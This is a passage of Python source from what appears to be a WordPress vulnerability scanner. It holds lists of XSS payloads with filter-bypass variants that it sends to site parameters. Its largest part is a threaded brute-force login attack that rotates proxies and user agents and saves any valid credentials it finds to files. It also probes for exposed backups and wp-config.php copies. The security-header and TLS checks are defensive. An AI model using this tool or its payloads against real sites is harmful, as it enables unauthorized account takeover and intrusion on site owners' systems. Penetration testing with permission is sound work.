                                    self.add_critical_issue(f"Union SQLi in parameter '{param}'", test_url)
                                    vulnerabilities_found += 1
                                    return True
        
        if vulnerabilities_found > 0:
            return True
        else:
            self.print_result("SUCCESS", "No SQL Injection vulnerabilities detected")
            return False
    
    def test_xss_vulnerabilities(self):
        """Test for Cross-Site Scripting vulnerabilities with advanced payloads"""
        self.print_test_header("XSS Testing", "Testing for Cross-Site Scripting vulnerabilities")
        
        # Advanced XSS payloads with bypass techniques
        xss_payloads = [
            # Basic XSS
            '<script>alert("XSS")</script>',
            '<img src=x onerror=alert("XSS")>',
            '\'"><script>alert("XSS")</script>',
            '<svg/onload=alert("XSS")>',
            '<iframe src="javascript:alert(`XSS`)">',
            '<body onload=alert("XSS")>',
            
            # Event handlers
            '<img src=x onerror=alert(1)>',
            '<svg onload=alert(1)>',
            '<body onload=alert(1)>',
            '<input onfocus=alert(1) autofocus>',
            
            # JavaScript URI
            'javascript:alert(1)',
            'JaVaScRiPt:alert(1)',
            'javascript:alert(1)//',
            
            # Data URI
            'data:text/html,<script>alert(1)</script>',
            'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==',
            
            # SVG payloads
            '<svg><script>alert(1)</script></svg>',
            '<svg><g onload="alert(1)"></g></svg>',
            
            # Bypass techniques
            '<scr<script>ipt>alert(1)</scr</script>ipt>',
            '<<script>script>alert(1)</script>',
            '<img src="x" onerror="alert`1`">',
            
            # HTML5 entities
            '&lt;script&gt;alert(1)&lt;/script&gt;',
            '%3Cscript%3Ealert(1)%3C/script%3E',
            
            # Unicode bypass
            '\u003Cscript\u003Ealert(1)\u003C/script\u003E',
            
            # No script tags
            '<img src=1 href=1 onerror="javascript:alert(1)">',
            '<audio src=1 onerror=alert(1)>',
            '<video src=1 onerror=alert(1)>',
            
            # Template injection
            '${alert(1)}',
            '{{alert(1)}}',
            '#{alert(1)}',
        ]
        
        test_params = ['q', 'search', 's', 'query', 'keyword', 'term', 'name', 'email', 'message']
        
        vulnerabilities_found = 0
        
        for param in test_params:
            for payload in xss_payloads[:10]:  # Limit for speed
                test_url = f"{self.base_url}/?{param}={urllib.parse.quote(payload)}"
                response = self.safe_request(test_url)
                
                if response and response.status_code == 200:
                    # Check if payload is reflected in response
                    response_text = response.text.lower()
                    
                    # Decode HTML entities for better detection
                    decoded_response = html.unescape(response_text)
                    
                    # Check for reflection
                    if payload.lower() in decoded_response or payload in response.text:
                        self.print_result("CRITICAL",
                                        f"Reflected XSS vulnerability in parameter '{param}'",
                                        test_url, f"Payload reflected: {payload[:50]}...")
                        self.add_critical_issue(f"XSS vulnerability in parameter '{param}'", test_url)
                        vulnerabilities_found += 1
                        break
                    
                    # Check for script execution context
                    script_indicators = [
                        '<script>',
                        'onerror=',
                        'onload=',
                        'javascript:',
                        'alert('
                    ]
                    
                    for indicator in script_indicators:
                        if indicator in response_text:
                            self.print_result("WARNING",
                                            f"Possible XSS in parameter '{param}' - Script context found",
                                            test_url, f"Indicator: {indicator}")
                            break
        
        # Test stored XSS in forms
        contact_forms = [
            self.base_url + '/wp-comments-post.php',
            self.base_url + '/contact',
            self.base_url + '/contact-form-7'
        ]
        
        for form_url in contact_forms:
            response = self.safe_request(form_url)
            if response and response.status_code == 200:
                self.print_result("INFO", f"Form found: {form_url}", form_url, "Check for stored XSS manually")
        
        if vulnerabilities_found > 0:
            return True
        else:
            self.print_result("SUCCESS", "No XSS vulnerabilities detected")
            return False
    
    def test_admin_ajax_security(self):
        """Test admin-ajax.php security with advanced testing"""
        self.print_test_header("Admin AJAX Security", "Testing admin-ajax.php endpoints")
        
        ajax_url = self.base_url + self.wp_paths['admin_ajax']
        
        response = self.safe_request(ajax_url)
        
        if response and response.status_code == 200:
            if 'admin-ajax' in response.text:
                self.print_result("WARNING", "admin-ajax.php accessible without authentication", 
                                ajax_url)
                
                # Test common AJAX actions with different methods
                ajax_actions = [
                    ('heartbeat', 'nop', 'POST'),
                    ('query-attachments', 'nop', 'POST'),
                    ('upload-attachment', 'nop', 'POST'),
                    ('delete-post', 'nop', 'POST'),
                    ('get-comments', 'nop', 'GET'),
                    ('wp_remove_post_lock', 'nop', 'POST'),
                    ('save-widget', 'nop', 'POST'),
                    ('widgets-order', 'nop', 'POST'),
                ]
                
                for action, callback, method in ajax_actions:
                    if method == 'POST':
                        test_data = {'action': action}
                        ajax_response = self.safe_request(ajax_url, method="POST", data=test_data)
                    else:
                        test_url = f"{ajax_url}?action={action}"
                        ajax_response = self.safe_request(test_url)
                    
                    if ajax_response and ajax_response.status_code == 200:
                        if '-1' in ajax_response.text or '0' in ajax_response.text:
                            self.print_result("SUCCESS", 
                                            f"AJAX action '{action}' requires authentication", 
                                            ajax_url)
                        else:
                            # Check if it might be accessible
                            if 'error' not in ajax_response.text.lower() and 'access denied' not in ajax_response.text.lower():
                                self.print_result("WARNING",
                                                f"AJAX action '{action}' may be accessible without auth",
                                                ajax_url, f"Response: {ajax_response.text[:100]}...")
            else:
                self.print_result("SUCCESS", "admin-ajax.php appears secured", ajax_url)
        else:
            self.print_result("SUCCESS", "admin-ajax.php not accessible or requires auth", ajax_url)
    
    def load_wordlists(self, username_file=None, password_file=None):
        """Load username and password wordlists"""
        # Load usernames
        if username_file and os.path.exists(username_file):
            try:
                with open(username_file, 'r', encoding='utf-8', errors='ignore') as f:
                    self.username_list = [line.strip() for line in f 
                                         if line.strip() and not line.startswith('#')]
                self.print_result("SUCCESS", 
                                f"Loaded {len(self.username_list)} usernames from {username_file}")
            except Exception as e:
                self.print_result("FAILED", f"Error loading username list: {str(e)}")
                # Load default usernames
                default_user_file = os.path.join(self.wordlists_dir, "default_usernames.txt")
                if os.path.exists(default_user_file):
                    with open(default_user_file, 'r') as f:
                        self.username_list = [line.strip() for line in f if line.strip()]
        else:
            # Load default usernames
            default_user_file = os.path.join(self.wordlists_dir, "default_usernames.txt")
            if os.path.exists(default_user_file):
                with open(default_user_file, 'r') as f:
                    self.username_list = [line.strip() for line in f if line.strip()]
                self.print_result("INFO", f"Loaded {len(self.username_list)} default usernames")
            else:
                self.username_list = ['admin', 'administrator', 'wordpress']
                self.print_result("WARNING", "Using minimal username list")
        
        # Load passwords
        if password_file and os.path.exists(password_file):
            try:
                with open(password_file, 'r', encoding='utf-8', errors='ignore') as f:
                    self.password_list = [line.strip() for line in f 
                                         if line.strip() and not line.startswith('#')]
                self.print_result("SUCCESS", 
                                f"Loaded {len(self.password_list)} passwords from {password_file}")
            except Exception as e:
                self.print_result("FAILED", f"Error loading password list: {str(e)}")
                # Load default passwords
                default_pass_file = os.path.join(self.wordlists_dir, "default_passwords.txt")
                if os.path.exists(default_pass_file):
                    with open(default_pass_file, 'r') as f:
                        self.password_list = [line.strip() for line in f if line.strip()]
        else:
            # Load default passwords
            default_pass_file = os.path.join(self.wordlists_dir, "default_passwords.txt")
            if os.path.exists(default_pass_file):
                with open(default_pass_file, 'r') as f:
                    self.password_list = [line.strip() for line in f if line.strip()]
                self.print_result("INFO", f"Loaded {len(self.password_list)} default passwords")
            else:
                self.password_list = ['admin', 'password', '123456']
                self.print_result("WARNING", "Using minimal password list")
        
        # Remove duplicates
        self.username_list = list(set(self.username_list))
        self.password_list = list(set(self.password_list))
        
        self.print_result("INFO", 
                         f"Total credentials to test: {len(self.username_list) * len(self.password_list):,}",
                         "", f"Usernames: {len(self.username_list)}, Passwords: {len(self.password_list)}")

    def load_proxy_list(self, proxy_file=None):
        """Load proxy list from file"""
        if proxy_file and os.path.exists(proxy_file):
            try:
                with open(proxy_file, 'r', encoding='utf-8') as f:
                    self.proxy_list = [line.strip() for line in f 
                                      if line.strip() and not line.startswith('#')]
                self.print_result("SUCCESS", f"Loaded {len(self.proxy_list)} proxies from {proxy_file}")
            except Exception as e:
                self.print_result("FAILED", f"Error loading proxy list: {str(e)}")
        else:
            self.proxy_list = []
    
    def rotate_proxy(self):
        """Rotate to next proxy in list"""
        if not self.proxy_list:
            return None
        
        proxy = self.proxy_list[self.current_proxy_index]
        self.current_proxy_index = (self.current_proxy_index + 1) % len(self.proxy_list)
        
        return {
            'http': proxy,
            'https': proxy
        }
    
    def test_single_login(self, username, password):
        """Test single username/password combination with advanced techniques"""
        login_url = self.base_url + self.wp_paths['login']
        
        # Get login page to extract nonce and cookies
        initial_response = self.safe_request(login_url)
        if not initial_response:
            return False, None, None
        
        # Extract WordPress nonce (security token) with multiple patterns
        nonce = self.extract_wp_nonce(initial_response.text)
        
        # Extract redirect URL
        redirect_to = self.extract_redirect_url(initial_response.text)
        
        # Get cookies from initial response
        initial_cookies = self.session.cookies.get_dict()
        
        # Prepare login data with different techniques
        login_data = {
            'log': username,
            'pwd': password,
            'wp-submit': 'Log In',
            'redirect_to': redirect_to,
            'testcookie': '1'
        }
        
        if nonce:
            login_data['wp_nonce'] = nonce
            login_data['_wpnonce'] = nonce
        
        # Add additional fields that might be expected
        login_data.update({
            'rememberme': 'forever',
            'action': 'login',
            'user_login': username,
            'user_pass': password
        })
        
        # Set headers with different User-Agents
        headers = {
            'Referer': login_url,
            'Content-Type': 'application/x-www-form-urlencoded',
            'Origin': self.base_url,
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.9',
            'Cache-Control': 'max-age=0',
            'Upgrade-Insecure-Requests': '1'
        }
        
        # Try different login techniques
        techniques = [
            {'headers': headers, 'cookies': initial_cookies},
            {'headers': {**headers, 'User-Agent': self.get_random_user_agent()}, 'cookies': initial_cookies},
            {'headers': headers, 'cookies': {}, 'allow_redirects': True},
            {'headers': headers, 'cookies': initial_cookies, 'allow_redirects': False}
        ]
        
        for technique in techniques:
            try:
                response = self.safe_request(
                    login_url, 
                    method="POST", 
                    data=login_data, 
                    headers=technique.get('headers', headers),
                    cookies=technique.get('cookies', initial_cookies),
                    allow_redirects=technique.get('allow_redirects', False),
                    timeout=10
                )
                
                if response:
                    success = self.check_login_success(response, username)
                    if success:
                        cookies = self.session.cookies.get_dict()
                        return True, response, cookies
            except:
                continue
        
        return False, None, None
    
    def extract_wp_nonce(self, html):
        """Extract WordPress nonce from HTML with multiple patterns"""
        patterns = [
            r'name="wp_nonce" value="([^"]+)"',
            r'name="_wpnonce" value="([^"]+)"',
            r'nonce=([a-f0-9]+)',
            r'"nonce":"([a-f0-9]+)"',
            r'id="_wpnonce" value="([^"]+)"',
            r'nonce":"([a-f0-9]{10,})"',
            r'ajax_nonce":"([a-f0-9]{10,})"',
            r'data-nonce="([^"]+)"'
        ]
        
        for pattern in patterns:
            match = re.search(pattern, html, re.IGNORECASE)
            if match:
                nonce = match.group(1)
                if len(nonce) >= 10:  # Valid nonce length
                    return nonce
        
        return None
    
    def extract_redirect_url(self, html):
        """Extract redirect URL from login form"""
        patterns = [
            r'name="redirect_to" value="([^"]+)"',
            r'redirect_to=([^&\s]+)',
            r'redirect_to%5D=([^&\s]+)',
            r'<input[^>]*name="redirect_to"[^>]*value="([^"]+)"',
            r'redirect_to" value="([^"]+)"'
        ]
        
        for pattern in patterns:
            match = re.search(pattern, html, re.IGNORECASE)
            if match:
                redirect_url = match.group(1)
                # Ensure it's a full URL
                if not redirect_url.startswith(('http://', 'https://')):
                    # Check if it's relative
                    if redirect_url.startswith('/'):
                        redirect_url = self.base_url + redirect_url
                    else:
                        redirect_url = self.base_url + '/' + redirect_url
                return redirect_url
        
        # Default redirect to admin panel
        return self.base_url + self.wp_paths['admin']
    
    def check_login_success(self, response, username):
        """Check if login was successful with multiple indicators"""
        success_indicators = [
            # Response status
            response.status_code == 302,
            response.status_code == 200 and 'wp-admin' in response.url,
            
            # Location header
            'Location' in response.headers and 
            ('wp-admin' in response.headers['Location'] or 
             'dashboard' in response.headers['Location'] or
             'profile.php' in response.headers['Location']),
            
            # Cookies - WordPress specific
            'wordpress_logged_in' in str(response.cookies) or
            'wp-settings' in str(response.cookies) or
            'wp-settings-time' in str(response.cookies),
            
            # Response content indicators
            'Dashboard' in response.text,
            'wp-admin-bar' in response.text,
            'admin-menu' in response.text,
            'Howdy,' in response.text and username in response.text,
            'Welcome to WordPress' in response.text,
            'Screen Options' in response.text,
            'Help' in response.text,
            'admin.php' in response.text,
            'profile.php' in response.text,
            
            # Additional indicators
            'logout' in response.text.lower() and 'wp-login.php' in response.text,
            'admin-ajax.php' in response.text,
            'post-new.php' in response.text,
            'edit.php' in response.text,
            
            # URL indicators
            'wp-admin' in response.url,
            'dashboard' in response.url,
            
            # Meta tags
            'wp-admin' in response.text and 'content="WordPress' in response.text
        ]
        
        # Check for error indicators
        error_indicators = [
            'ERROR:',
            'Invalid username',
            'The password you entered',
            'Lost your password',
            'login_error',
            'incorrect_password',
            'unknown email address',
            'Invalid email',
            'Please try again',
            'too many times',
            'locked out'
        ]
        
        # If any error indicator is present, login failed
        for error in error_indicators:
            if error in response.text:
                return False
        
        # If any success indicator is present, login succeeded
        for indicator in success_indicators:
            if indicator:
                return True
        
        # Check for redirect to admin area
        if response.history:
            for resp in response.history:
                if resp.status_code == 302 and 'wp-admin' in resp.headers.get('Location', ''):
                    return True
        
        return False
    
    def brute_force_attack(self, mode="both", specific_username=None, 
                          specific_password=None, max_workers=5, 
                          max_attempts=None, stop_on_success=True):
        """
        Perform brute force attack on WordPress login with all modes
        
        Args:
            mode (str): "both", "username_only", "password_only", "single"
            specific_username (str): Specific username for password_only mode
            specific_password (str): Specific password for username_only mode
            max_workers (int): Number of concurrent threads
            max_attempts (int): Maximum number of attempts
            stop_on_success (bool): Stop after first successful login
        """
        self.print_test_header("Brute Force Attack", 
                             f"Testing login credentials (Mode: {mode})")
        
        # Verify login page is accessible
        if not self.test_login_page():
            self.print_result("FAILED", "Cannot proceed with brute force - login page not accessible")
            return []
        
        login_url = self.base_url + self.wp_paths['login']
        self.print_result("INFO", f"Target login URL: {login_url}")
        
        # Generate test combinations based on mode
        test_combinations = []
        
        if mode == "both":
            # لیست یوزرنیم + لیست پسورد
            for username in self.username_list:
                for password in self.password_list:
                    test_combinations.append((username, password))
            self.print_result("INFO", "Mode: Username List + Password List")
            
        elif mode == "username_only" and specific_password:
            # لیست یوزرنیم + پسورد مشخص
            for username in self.username_list:
                test_combinations.append((username, specific_password))
            self.print_result("INFO", f"Mode: Username List + Specific Password: {specific_password}")
            
        elif mode == "password_only" and specific_username:
            # یوزرنیم مشخص + لیست پسورد
            for password in self.password_list:
                test_combinations.append((specific_username, password))
            self.print_result("INFO", f"Mode: Specific Username: {specific_username} + Password List")
            
        elif mode == "single" and specific_username and specific_password:
            # یوزرنیم مشخص + پسورد مشخص
            test_combinations.append((specific_username, specific_password))
            self.print_result("INFO", f"Mode: Single Credential: {specific_username}:{specific_password}")
            
        else:
            self.print_result("FAILED", f"Invalid mode or missing parameters: {mode}")
            print(f"{Fore.YELLOW}Available modes:{Style.RESET_ALL}")
            print(f"  both: Username list + Password list")
            print(f"  username_only: Username list + Specific password (use --password)")
            print(f"  password_only: Specific username + Password list (use --username)")
            print(f"  single: Single username + Single password (use --username and --password)")
            return []
        
        # Limit attempts if specified
        if max_attempts and len(test_combinations) > max_attempts:
            test_combinations = random.sample(test_combinations, max_attempts)
            self.print_result("INFO", f"Limited to {max_attempts} random attempts")
        
        total_tests = len(test_combinations)
        self.print_result("INFO", 
                         f"Total combinations to test: {total_tests:,}",
                         "", 
                         f"Mode: {mode}, Workers: {max_workers}")
        
        if total_tests == 0:
            self.print_result("WARNING", "No test combinations generated")
            return []
        
        # Progress tracking
        found_credentials = []
        tested = 0
        start_time = time.time()
        
        # Display progress bar
        print(f"\n{Fore.CYAN}[*] Starting brute force attack...{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}Progress:{Style.RESET_ALL}")
        
        # Thread worker function
        def test_worker(username, password):
            try:
                # Rotate proxy if available
                if self.proxy_list:
                    self.session.proxies.update(self.rotate_proxy())
                
                success, response, cookies = self.test_single_login(username, password)
                
                if success:
                    return True, username, password, cookies
                else:
                    return False, username, password, None
                    
            except Exception as e:
                return None, username, password, str(e)
        
        # Execute with thread pool
        with ThreadPoolExecutor(max_workers=max_workers) as executor:
            # Submit all tasks
            future_to_cred = {
                executor.submit(test_worker, user, pwd): (user, pwd) 
                for user, pwd in test_combinations
            }
            
            # Process results as they complete
            for future in as_completed(future_to_cred):
                tested += 1
                username, password = future_to_cred[future]
                
                try:
                    result = future.result(timeout=30)
                    
                    if result[0] is None:  # Error
                        error_msg = result[3]
                        self.print_result("WARNING", 
                                         f"Error testing {username}:{password}",
                                         "", f"Error: {error_msg[:50]}")
                    elif result[0]:  # Success
                        username, password, cookies = result[1], result[2], result[3]
                        credential = f"{username}:{password}"
                        
                        self.print_result("CRITICAL",
                                         f"✅ SUCCESSFUL LOGIN: {credential}",
                                         login_url,
                                         "CRITICAL: Valid credentials found!")
                        
                        found_credentials.append({
                            'username': username,
                            'password': password,
                            'cookies': cookies,
                            'timestamp': datetime.now().isoformat(),
                            'url': login_url
                        })
                        
                        self.results["brute_force_results"]["successful_logins"].append(credential)
                        self.add_critical_issue(f"Valid credentials found: {credential}", login_url)
                        
                        if stop_on_success:
                            # Cancel remaining tasks
                            for f in future_to_cred:
                                f.cancel()
                            executor.shutdown(wait=False)
                            break
                    else:  # Failed login
                        self.results["brute_force_results"]["failed_logins"] += 1
                
                except Exception as e:
                    self.print_result("WARNING", 
                                     f"Exception testing {username}:{password}",
                                     "", f"Exception: {str(e)[:50]}")
                
                # Update progress every 10 attempts
                if tested % 10 == 0 or tested == total_tests:
                    self.update_progress(tested, total_tests, len(found_credentials), start_time)
        
        # Final progress update
        self.update_progress(tested, total_tests, len(found_credentials), start_time, final=True)
        
        # Summary
        elapsed_time = time.time() - start_time
        self.results["brute_force_results"]["attempts"] = tested
        
        if found_credentials:
            self.print_result("CRITICAL",
                             f"Found {len(found_credentials)} valid credentials in {elapsed_time:.1f}s!",
                             "",
                             f"Tested {tested}/{total_tests} combinations ({tested/elapsed_time:.1f} req/sec)")
            
            # Display found credentials
            print(f"\n{Fore.RED}{'='*60}")
            print(f"🔥 CRITICAL FINDINGS - VALID CREDENTIALS")
            print(f"{'='*60}{Style.RESET_ALL}")
            
            for i, cred in enumerate(found_credentials, 1):
                print(f"{Fore.RED}{i}. {Fore.YELLOW}Username: {Fore.WHITE}{cred['username']}")
                print(f"   {Fore.YELLOW}Password: {Fore.WHITE}{cred['password']}")
                print(f"   {Fore.CYAN}URL: {Fore.WHITE}{cred['url']}")
                print(f"   {Fore.CYAN}Time: {Fore.WHITE}{cred['timestamp']}")
                print()
            
            # Save credentials to file
            self.save_credentials(found_credentials)
            
        else:
            self.print_result("SUCCESS",
                             f"No valid credentials found in {elapsed_time:.1f}s",
                             "",
                             f"Tested {tested}/{total_tests} combinations")
        
        return found_credentials
    
    def update_progress(self, current, total, found, start_time, final=False):
        """Update progress display"""
        progress = (current / total) * 100
        elapsed = time.time() - start_time
        speed = current / elapsed if elapsed > 0 else 0
        
        # Progress bar
        bar_length = 40
        filled_length = int(bar_length * current // total)
        bar = '█' * filled_length + '░' * (bar_length - filled_length)
        
        if final:
            end_char = "\n"
        else:
            end_char = "\r"
        
        print(f"  {Fore.CYAN}[{bar}] {progress:5.1f}% | "
              f"{Fore.YELLOW}{current:,}/{total:,} | "
              f"{Fore.GREEN}{speed:.1f} req/sec | "
              f"{Fore.RED if found else Fore.GREEN}Found: {found}{Style.RESET_ALL}", 
              end=end_char, flush=True)
    
    def save_credentials(self, credentials):
        """Save found credentials to file"""
        if not credentials:
            return
        
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        creds_file = os.path.join(self.reports_dir, f"found_credentials_{timestamp}.json")
        
        try:
            with open(creds_file, 'w', encoding='utf-8') as f:
                json.dump(credentials, f, indent=4, ensure_ascii=False)
            
            self.print_result("SUCCESS",
                             f"Credentials saved to: {creds_file}",
                             "",
                             f"Total credentials: {len(credentials)}")
            
            # Also save in simple text format
            txt_file = os.path.join(self.reports_dir, f"found_credentials_{timestamp}.txt")
            with open(txt_file, 'w', encoding='utf-8') as f:
                f.write(f"WordPress Credentials Found\n")
                f.write(f"Scan Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                f.write(f"Target: {self.base_url}\n")
                f.write(f"=" * 60 + "\n\n")
                
                for i, cred in enumerate(credentials, 1):
                    f.write(f"[{i}] Username: {cred['username']}\n")
                    f.write(f"    Password: {cred['password']}\n")
                    f.write(f"    Found at: {cred['timestamp']}\n")
                    f.write(f"    Login URL: {cred['url']}\n")
                    f.write(f"-" * 40 + "\n")
            
            self.print_result("INFO", f"Text report saved to: {txt_file}")
            
        except Exception as e:
            self.print_result("FAILED", f"Error saving credentials: {str(e)}")
    
    def add_critical_issue(self, issue, url=""):
        """Add critical issue to results"""
        self.results["critical_issues"].append({
            "issue": issue,
            "url": url,
            "timestamp": datetime.now().isoformat()
        })
    
    def test_security_headers(self):
        """Test HTTP security headers"""
        self.print_test_header("Security Headers", "Checking HTTP security headers")
        
        response = self.safe_request(self.base_url)
        
        if not response:
            self.print_result("FAILED", "Could not retrieve headers")
            return
        
        headers = response.headers
        missing_headers = []
        
        security_headers = {
            'X-Frame-Options': {
                'description': 'Prevents clickjacking attacks',
                'recommended': ['DENY', 'SAMEORIGIN'],
                'critical': False
            },
            'X-Content-Type-Options': {
                'description': 'Prevents MIME type sniffing',
                'recommended': ['nosniff'],
                'critical': True
            },
            'X-XSS-Protection': {
                'description': 'Cross-site scripting protection',
                'recommended': ['1; mode=block'],
                'critical': True
            },
            'Content-Security-Policy': {
                'description': 'Content Security Policy',
                'recommended': ['default-src', 'script-src', 'style-src'],
                'critical': True
            },
            'Strict-Transport-Security': {
                'description': 'HTTP Strict Transport Security',
                'recommended': ['max-age=', 'includeSubDomains', 'preload'],
                'critical': True
            },
            'Referrer-Policy': {
                'description': 'Referrer policy',
                'recommended': ['no-referrer', 'strict-origin-when-cross-origin', 'same-origin'],
                'critical': False
            },
            'Permissions-Policy': {
                'description': 'Permissions policy',
                'recommended': ['camera', 'microphone', 'geolocation'],
                'critical': False
            },
            'X-Permitted-Cross-Domain-Policies': {
                'description': 'Cross-domain policy',
                'recommended': ['none'],
                'critical': False
            },
            'X-Download-Options': {
                'description': 'Prevent file download opening',
                'recommended': ['noopen'],
                'critical': False
            }
        }
        
        for header, info in security_headers.items():
            if header in headers:
                header_value = headers[header]
                is_recommended = any(rec in header_value for rec in info['recommended'])
                
                if is_recommended:
                    self.print_result("SUCCESS", 
                                     f"{header}: {header_value[:50]}...",
                                     "", 
                                     info['description'])
                else:
                    self.print_result("WARNING" if info['critical'] else "INFO",
                                     f"{header} present but not optimal",
                                     "",
                                     f"Value: {header_value[:50]}... | {info['description']}")
            else:
                if info['critical']:
                    self.print_result("FAILED",
                                     f"{header} header missing",
                                     "",
                                     f"CRITICAL: {info['description']}")
                    missing_headers.append(header)
                else:
                    self.print_result("WARNING",
                                     f"{header} header missing",
                                     "",
                                     info['description'])
                    missing_headers.append(header)
        
        # Calculate security headers score
        if security_headers:
            score = ((len(security_headers) - len(missing_headers)) / len(security_headers)) * 100
            self.print_result("INFO",
                             f"Security Headers Score: {score:.1f}%",
                             "",
                             f"Missing: {len(missing_headers)}/{len(security_headers)} headers")
            
            # Add recommendation
            if missing_headers:
                self.results["recommendations"].append({
                    "priority": "HIGH",
                    "recommendation": "Implement missing security headers",
                    "action": f"Add headers: {', '.join(missing_headers[:3])}"
                })
    
    def test_ssl_tls(self):
        """Test SSL/TLS configuration"""
        self.print_test_header("SSL/TLS Security", "Checking SSL certificate and configuration")
        
        try:
            # Parse URL
            parsed_url = urllib.parse.urlparse(self.base_url)
            hostname = parsed_url.hostname
            
            if not hostname:
                self.print_result("WARNING", "Invalid URL - cannot extract hostname")
                return
            
            # Check if HTTPS is used
            if parsed_url.scheme != 'https':
                self.print_result("WARNING", "Site not using HTTPS", self.base_url)
                self.results["recommendations"].append({
                    "priority": "HIGH",
                    "recommendation": "Implement HTTPS",
                    "action": "Install SSL certificate and redirect HTTP to HTTPS"
                })
                return
            
            port = parsed_url.port or 443
            
            # Create SSL context with modern settings
            context = ssl.create_default_context()
            context.check_hostname = True
            context.verify_mode = ssl.CERT_REQUIRED
            
            with socket.create_connection((hostname, port), timeout=10) as sock:
                with context.wrap_socket(sock, server_hostname=hostname) as ssock:
                    cert = ssock.getpeercert()
                    
                    # Check certificate validity
                    cert_expires = ssl.cert_time_to_seconds(cert['notAfter'])
                    current_time = time.time()
                    days_remaining = (cert_expires - current_time) / 86400
                    
                    if days_remaining > 30:
                        self.print_result("SUCCESS",
                                         f"SSL certificate valid for {days_remaining:.0f} more days",
                                         "",
                                         f"Expires: {cert['notAfter']}")
                    elif days_remaining > 0:
                        self.print_result("WARNING",
                                         f"SSL certificate expires in {days_remaining:.0f} days",
                                         "",
                                         f"Expires: {cert['notAfter']}")
                        self.results["recommendations"].append({
                            "priority": "MEDIUM",
                            "recommendation": "Renew SSL certificate",
                            "action": f"Certificate expires in {days_remaining:.0f} days"
                        })
                    else:
                        self.print_result("CRITICAL",
                                         "SSL certificate has expired!",
                                         "",
                                         f"Expired: {cert['notAfter']}")
                        self.add_critical_issue("SSL certificate expired", self.base_url)
                    
                    # Check TLS version
                    tls_version = ssock.version()
                    secure_versions = ['TLSv1.2', 'TLSv1.3']
                    deprecated_versions = ['SSLv2', 'SSLv3', 'TLSv1', 'TLSv1.1']
                    
                    if tls_version in secure_versions:
                        self.print_result("SUCCESS",
                                         f"TLS version: {tls_version}",
                                         "",
                                         "Using secure TLS version")
                    elif tls_version in deprecated_versions:
                        self.print_result("CRITICAL",
                                         f"TLS version: {tls_version}",
                                         "",
                                         "CRITICAL: Using deprecated/insecure TLS version")
                        self.add_critical_issue(f"Deprecated TLS version: {tls_version}", self.base_url)
                    else:
                        self.print_result("WARNING",
                                         f"TLS version: {tls_version}",
                                         "",
                                         "Consider upgrading to TLS 1.2 or higher")
                    
                    # Check cipher
                    cipher = ssock.cipher()
                    if cipher:
                        cipher_name, tls_version, bits = cipher
                        self.print_result("INFO",
                                         f"Cipher: {cipher_name}",
                                         "",
                                         f"Bits: {bits}, Protocol: {tls_version}")
                        
                        # Check for weak ciphers
                        weak_ciphers = ['RC4', 'DES', '3DES', 'MD5', 'NULL', 'EXPORT', 'ANON']
                        if any(weak in cipher_name for weak in weak_ciphers):
                            self.print_result("CRITICAL",
                                             f"Weak cipher detected: {cipher_name}",
                                             "",
                                             "CRITICAL: Using weak encryption cipher")
                            self.add_critical_issue(f"Weak cipher: {cipher_name}", self.base_url)
        
        except ssl.SSLError as e:
            self.print_result("WARNING", f"SSL/TLS error: {str(e)[:50]}")
        except socket.timeout:
            self.print_result("WARNING", "SSL/TLS check timeout")
        except Exception as e:
            self.print_result("WARNING", f"SSL/TLS check failed: {str(e)[:50]}")
    
    def test_backup_files(self):
        """Test for backup files exposure"""
        self.print_test_header("Backup Files", "Checking for exposed backup files")
        
        backup_patterns = [
            'backup', 'back', 'bak', 'old', 'temp', 'tmp', 
            'archive', 'copy', 'duplicate', 'save', 'db', 'database',
            'dump', 'export', 'sql', 'wp', 'wordpress'
        ]
        
        extensions = [
            '.zip', '.tar', '.tar.gz', '.tgz', '.rar', '.7z',
            '.sql', '.db', '.dump', '.backup', '.bak', '.old',
            '.txt', '.log', '.tmp', '.temp', '.gz', '.bz2'
        ]
        
        found_backups = []
        
        for pattern in backup_patterns[:5]:  # Limit to first 5 patterns
            for ext in extensions[:5]:  # Limit to first 5 extensions
                test_urls = [
                    f"{self.base_url}/{pattern}{ext}",
                    f"{self.base_url}/{pattern}.wp{ext}",
                    f"{self.base_url}/wp-{pattern}{ext}",
                    f"{self.base_url}/database{ext}",
                    f"{self.base_url}/wp_backup{ext}",
                    f"{self.base_url}/{pattern}_wp{ext}",
                    f"{self.base_url}/wp.{pattern}{ext}",
                    f"{self.base_url}/backup_{pattern}{ext}"
                ]
                
                for test_url in test_urls:
                    response = self.safe_request(test_url)
                    if response and response.status_code == 200:
                        # Check if it looks like a backup file
                        content_length = len(response.content)
                        if content_length > 100:  # Not empty
                            content_type = response.headers.get('Content-Type', '')
                            is_backup = False
                            
                            # Check content type
                            if any(x in content_type for x in ['zip', 'tar', 'gzip', 'sql', 'octet-stream']):
                                is_backup = True
                            
                            # Check file extension in response
                            if ext in response.text[:1000]:
                                is_backup = True
                            
                            # Check common backup file indicators
                            backup_indicators = [
                                'SQL dump',
                                'Database dump',
                                'Backup of',
                                'WP_',
                                'CREATE TABLE',
                                'INSERT INTO'
                            ]
                            
                            for indicator in backup_indicators:
                                if indicator in response.text[:5000]:
                                    is_backup = True
                                    break
                            
                            if is_backup:
                                found_backups.append(test_url)
                                self.print_result("FAILED",
                                                 f"Backup file found: {test_url}",
                                                 test_url,
                                                 f"Size: {content_length:,} bytes, Type: {content_type}")
                                break  # Move to next pattern
        
        if found_backups:
            self.print_result("CRITICAL", 
                             f"Found {len(found_backups)} exposed backup files!",
                             "",
                             f"Backup files: {', '.join([os.path.basename(f) for f in found_backups[:3]])}")
            for backup in found_backups:
                self.add_critical_issue(f"Exposed backup file: {os.path.basename(backup)}", backup)
        else:
            self.print_result("SUCCESS", "No exposed backup files found")
    
    def test_wp_config(self):
        """Test for wp-config.php exposure"""
        self.print_test_header("WP-Config Security", "Checking wp-config.php exposure")
        
        config_urls = [
            self.base_url + '/wp-config.php',
            self.base_url + '/wp-config.php.bak',
            self.base_url + '/wp-config.php.save',
            self.base_url + '/wp-config.php.old',
            self.base_url + '/wp-config.php.backup',
            self.base_url + '/wp-config.php~',
            self.base_url + '/wp-config.txt',
            self.base_url + '/configuration.php',
            self.base_url + '/wp-config-sample.php',
            self.base_url + '/config.php',
